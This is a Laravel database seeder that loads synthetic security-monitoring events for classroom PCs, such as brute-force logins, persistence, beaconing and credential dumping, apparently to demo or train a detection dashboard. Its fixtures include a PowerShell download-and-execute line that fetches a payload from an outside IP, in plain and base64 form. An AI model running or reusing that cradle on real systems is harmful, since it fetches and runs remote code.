<?php

namespace Database\Seeders;

use Illuminate\Database\Seeder;
use Illuminate\Support\Facades\DB;

class SecurityEventSeeder extends Seeder
{
    public function run(): void
    {
        $analystId = DB::table('users')->where('email', 'analyst@sentinel.dev')->value('id');
        $adminId   = DB::table('users')->where('email', 'admin@sentinel.dev')->value('id');

        $events = [
            // === BRUTE FORCE CLUSTER (Dec 5, 02:14 AM) — 5 events, same source IP ===
            [
                'user_id'    => null,
                'event_type' => 'failed_login',
                'severity'   => 'high',
                'source'     => 'CLASSROOM-PC-03',
                'action'     => 'Failed login attempt on account: administrator',
                'description'=> 'Account login failed 5 consecutive times. Source IP: 192.168.1.44.',
                'ip_address' => '192.168.1.44',
                'user_agent' => null,
                'metadata'   => json_encode(['event_id' => 4625, 'logon_type' => 3, 'target_account' => 'administrator', 'failure_reason' => 'Unknown user or bad password']),
                'occured_at' => '2026-12-05 02:14:11',
            ],
            [
                'user_id'    => null,
                'event_type' => 'failed_login',
                'severity'   => 'high',
                'source'     => 'CLASSROOM-PC-03',
                'action'     => 'Failed login attempt on account: administrator',
                'description'=> 'Repeated authentication failure. Possible brute force.',
                'ip_address' => '192.168.1.44',
                'user_agent' => null,
                'metadata'   => json_encode(['event_id' => 4625, 'logon_type' => 3, 'target_account' => 'administrator', 'attempt_count' => 2]),
                'occured_at' => '2026-12-05 02:14:23',
            ],
            [
                'user_id'    => null,
                'event_type' => 'failed_login',
                'severity'   => 'high',
                'source'     => 'CLASSROOM-PC-03',
                'action'     => 'Failed login attempt on account: administrator',
                'description'=> 'Repeated authentication failure. Possible brute force.',
                'ip_address' => '192.168.1.44',
                'user_agent' => null,
                'metadata'   => json_encode(['event_id' => 4625, 'logon_type' => 3, 'target_account' => 'administrator', 'attempt_count' => 3]),
                'occured_at' => '2026-12-05 02:14:35',
            ],
            [
                'user_id'    => null,
                'event_type' => 'failed_login',
                'severity'   => 'high',
                'source'     => 'CLASSROOM-PC-03',
                'action'     => 'Failed login attempt on account: administrator',
                'description'=> 'Repeated authentication failure. Possible brute force.',
                'ip_address' => '192.168.1.44',
                'user_agent' => null,
                'metadata'   => json_encode(['event_id' => 4625, 'logon_type' => 3, 'target_account' => 'administrator', 'attempt_count' => 4]),
                'occured_at' => '2026-12-05 02:14:47',
            ],
            [
                'user_id'    => null,
                'event_type' => 'failed_login',
                'severity'   => 'critical',
                'source'     => 'CLASSROOM-PC-03',
                'action'     => 'BRUTE FORCE: 5+ failed login attempts in under 60 seconds',
                'description'=> 'Threshold exceeded: 5 failed attempts in 36 seconds from 192.168.1.44. Rule triggered.',
                'ip_address' => '192.168.1.44',
                'user_agent' => null,
                'metadata'   => json_encode(['event_id' => 4625, 'logon_type' => 3, 'target_account' => 'administrator', 'attempt_count' => 5, 'rule_triggered' => 'brute_force_threshold']),
                'occured_at' => '2026-12-05 02:14:47',
            ],

            // === SUSPICIOUS PROCESS (Dec 6) — Excel spawning cmd.exe ===
            [
                'user_id'    => $analystId,
                'event_type' => 'suspicious_process',
                'severity'   => 'high',
                'source'     => 'CLASSROOM-PC-07',
                'action'     => 'EXCEL.EXE spawned cmd.exe with encoded argument',
                'description'=> 'Microsoft Excel spawned a command shell, possibly via malicious macro. MITRE T1059.003.',
                'ip_address' => '192.168.1.107',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'event_id'      => 4688,
                    'parent_process'=> 'EXCEL.EXE',
                    'parent_pid'    => 2341,
                    'child_process' => 'cmd.exe',
                    'child_pid'     => 5192,
                    'command_line'  => 'cmd.exe /c powershell -enc SGVsbG8gV29ybGQ=',
                    'user'          => 'CLASSROOM\\student07',
                ]),
                'occured_at' => '2026-12-06 09:47:33',
            ],

            // === REGISTRY MODIFICATION (Dec 6) — Run key persistence ===
            [
                'user_id'    => $analystId,
                'event_type' => 'registry_modification',
                'severity'   => 'medium',
                'source'     => 'CLASSROOM-PC-07',
                'action'     => 'Registry Run key modified — possible persistence mechanism',
                'description'=> 'New value added to HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run. MITRE T1547.001.',
                'ip_address' => '192.168.1.107',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'sysmon_event_id' => 13,
                    'registry_key'    => 'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
                    'value_name'      => 'WindowsDefenderHelper',
                    'value_data'      => 'C:\\Users\\student07\\AppData\\Roaming\\helper.exe',
                    'process'         => 'cmd.exe',
                    'pid'             => 5192,
                ]),
                'occured_at' => '2026-12-06 09:48:01',
            ],

            // === NEW SERVICE INSTALLED (Dec 4) ===
            [
                'user_id'    => null,
                'event_type' => 'new_service_installed',
                'severity'   => 'high',
                'source'     => 'CLASSROOM-PC-02',
                'action'     => 'Unknown service installed: SvcHostHelper32',
                'description'=> 'New Windows service installed by non-system account. MITRE T1543.003.',
                'ip_address' => '192.168.1.102',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'event_id'     => 7045,
                    'service_name' => 'SvcHostHelper32',
                    'service_file' => 'C:\\Windows\\Temp\\svchost32.exe',
                    'service_type' => 'Win32OwnProcess',
                    'start_type'   => 'AutoStart',
                    'account'      => 'LocalSystem',
                ]),
                'occured_at' => '2026-12-04 15:22:44',
            ],

            // === RDP FROM EXTERNAL IP (Dec 8) ===
            [
                'user_id'    => null,
                'event_type' => 'rdp_connection',
                'severity'   => 'critical',
                'source'     => 'CLASSROOM-PC-11',
                'action'     => 'RDP login from external IP: 185.220.101.47',
                'description'=> 'Remote Desktop connection from public internet IP. Possibly compromised credentials. MITRE T1021.001.',
                'ip_address' => '185.220.101.47',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'event_id'      => 4624,
                    'logon_type'    => 10,
                    'target_account'=> 'student11',
                    'source_ip'     => '185.220.101.47',
                    'source_port'   => 51204,
                    'ip_reputation' => 'known_tor_exit_node',
                ]),
                'occured_at' => '2026-12-08 03:17:09',
            ],

            // === LARGE DATA TRANSFER (Dec 9) ===
            [
                'user_id'    => $analystId,
                'event_type' => 'large_data_transfer',
                'severity'   => 'high',
                'source'     => 'CLASSROOM-PC-15',
                'action'     => 'Unusual outbound transfer: 487MB to 45.33.32.156 over port 443',
                'description'=> 'Single process transferred 487MB outbound in 8 minutes. Possible exfiltration. MITRE T1041.',
                'ip_address' => '45.33.32.156',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'sysmon_event_id'  => 3,
                    'process'          => 'svchost32.exe',
                    'pid'              => 3312,
                    'destination_ip'   => '45.33.32.156',
                    'destination_port' => 443,
                    'bytes_sent'       => 510631936,
                    'duration_seconds' => 487,
                ]),
                'occured_at' => '2026-12-09 11:04:17',
            ],

            // === POWERSHELL ENCODED COMMAND (Dec 7 — worst event) ===
            [
                'user_id'    => null,
                'event_type' => 'powershell_execution',
                'severity'   => 'critical',
                'source'     => 'CLASSROOM-PC-07',
                'action'     => 'Encoded PowerShell command executed via cmd.exe',
                'description'=> 'Base64-encoded PowerShell bypasses logging. Decoded: IEX (New-Object Net.WebClient).DownloadString(\'http://45.33.32.156/payload\'). MITRE T1059.001.',
                'ip_address' => '192.168.1.107',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'event_id'       => 4104,
                    'script_block'   => 'IEX (New-Object Net.WebClient).DownloadString(\'http://45.33.32.156/payload\')',
                    'encoded_command'=> 'SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vNDUuMzMuMzIuMTU2L3BheWxvYWQnKQ==',
                    'parent_process' => 'cmd.exe',
                    'user'           => 'CLASSROOM\\student07',
                    'mitre'          => 'T1059.001',
                ]),
                'occured_at' => '2026-12-07 14:33:52',
            ],

            // === DNS ANOMALY (Dec 3) ===
            [
                'user_id'    => null,
                'event_type' => 'dns_anomaly',
                'severity'   => 'medium',
                'source'     => 'CLASSROOM-PC-19',
                'action'     => 'High-frequency DNS queries to unknown domain: a1b2c3d4.ngrok.io',
                'description'=> 'Process made 340 DNS queries to same domain in 5 minutes. Possible C2 beaconing. MITRE T1071.004.',
                'ip_address' => '192.168.1.119',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'sysmon_event_id' => 22,
                    'process'         => 'chrome.exe',
                    'pid'             => 7823,
                    'query_name'      => 'a1b2c3d4.ngrok.io',
                    'query_count'     => 340,
                    'window_seconds'  => 300,
                    'domain_age_days' => 3,
                ]),
                'occured_at' => '2026-12-03 16:51:28',
            ],

            // === MALWARE DETECTED (Dec 8) ===
            [
                'user_id'    => $adminId,
                'event_type' => 'malware_detected',
                'severity'   => 'critical',
                'source'     => 'CLASSROOM-PC-23',
                'action'     => 'Trojan detected: Trojan.GenericKD.72841933',
                'description'=> 'Antivirus identified and quarantined a Trojan dropper. File was attempting to disable Windows Defender. MITRE T1562.001.',
                'ip_address' => '192.168.1.123',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'malware_name'  => 'Trojan.GenericKD.72841933',
                    'file_path'     => 'C:\\Users\\student23\\Downloads\\setup_v2.exe',
                    'file_hash_md5' => 'a3f5b2c1d4e6f7a8b9c0d1e2f3a4b5c6',
                    'action_taken'  => 'quarantined',
                    'av_engine'     => 'Windows Defender',
                    'mitre'         => 'T1562.001',
                ]),
                'occured_at' => '2026-12-08 11:05:44',
            ],

            // === USB INSERTION (Dec 3) ===
            [
                'user_id'    => null,
                'event_type' => 'usb_insertion',
                'severity'   => 'low',
                'source'     => 'CLASSROOM-PC-08',
                'action'     => 'USB storage device inserted: SanDisk Ultra 32GB',
                'description'=> 'Removable storage device connected during class hours. Policy check required.',
                'ip_address' => '192.168.1.108',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'device_vendor'    => 'SanDisk',
                    'device_product'   => 'Ultra 32GB',
                    'device_serial'    => 'SN1234567890AB',
                    'drive_letter'     => 'E:',
                    'user'             => 'CLASSROOM\\student08',
                ]),
                'occured_at' => '2026-12-03 10:14:03',
            ],

            // === PORT SCAN (Dec 3) ===
            [
                'user_id'    => null,
                'event_type' => 'port_scan',
                'severity'   => 'medium',
                'source'     => 'CLASSROOM-PC-01',
                'action'     => 'Internal port scan detected from 192.168.1.101',
                'description'=> 'Port scan of 1024 common ports detected originating from CLASSROOM-PC-01. Tool signature matches nmap. MITRE T1046.',
                'ip_address' => '192.168.1.101',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'scan_type'      => 'SYN_SCAN',
                    'ports_scanned'  => 1024,
                    'scan_duration'  => 12,
                    'targets'        => ['192.168.1.0/24'],
                    'tool_signature' => 'nmap',
                    'mitre'          => 'T1046',
                ]),
                'occured_at' => '2026-12-03 13:38:19',
            ],

            // === LSASS ACCESS (Dec 7 — same machine as PowerShell event) ===
            [
                'user_id'    => null,
                'event_type' => 'credential_access',
                'severity'   => 'critical',
                'source'     => 'CLASSROOM-PC-07',
                'action'     => 'Suspicious process accessed LSASS memory — possible credential dump',
                'description'=> 'Unknown process opened handle to lsass.exe with PROCESS_VM_READ access. Classic Mimikatz pattern. MITRE T1003.001.',
                'ip_address' => '192.168.1.107',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'sysmon_event_id'   => 10,
                    'source_process'    => 'helper.exe',
                    'source_pid'        => 6241,
                    'target_process'    => 'lsass.exe',
                    'target_pid'        => 684,
                    'access_rights'     => '0x1010',
                    'access_rights_name'=> 'PROCESS_VM_READ | PROCESS_QUERY_LIMITED_INFORMATION',
                    'mitre'             => 'T1003.001',
                ]),
                'occured_at' => '2026-12-07 14:35:21',
            ],

            // === SCHEDULED TASK CREATED (Dec 4) ===
            [
                'user_id'    => null,
                'event_type' => 'scheduled_task',
                'severity'   => 'medium',
                'source'     => 'CLASSROOM-PC-02',
                'action'     => 'Scheduled task created: WindowsUpdateCheck',
                'description'=> 'New scheduled task registered. Runs every 15 minutes. Created by non-admin account. MITRE T1053.005.',
                'ip_address' => '192.168.1.102',
                'user_agent' => null,
                'metadata'   => json_encode([
                    'event_id'     => 4698,
                    'task_name'    => '\\WindowsUpdateCheck',
                    'task_content' => 'C:\\Windows\\Temp\\svchost32.exe --beacon',
                    'created_by'   => 'CLASSROOM\\student02',
                    'trigger'      => 'every 15 minutes',
                    'mitre'        => 'T1053.005',
                ]),
                'occured_at' => '2026-12-04 15:23:12',
            ],
        ];

        $now = now();
        $rows = array_map(fn($e) => array_merge($e, [
            'created_at' => $now,
            'updated_at' => $now,
        ]), $events);

        DB::table('security_events')->insert($rows);
    }
}
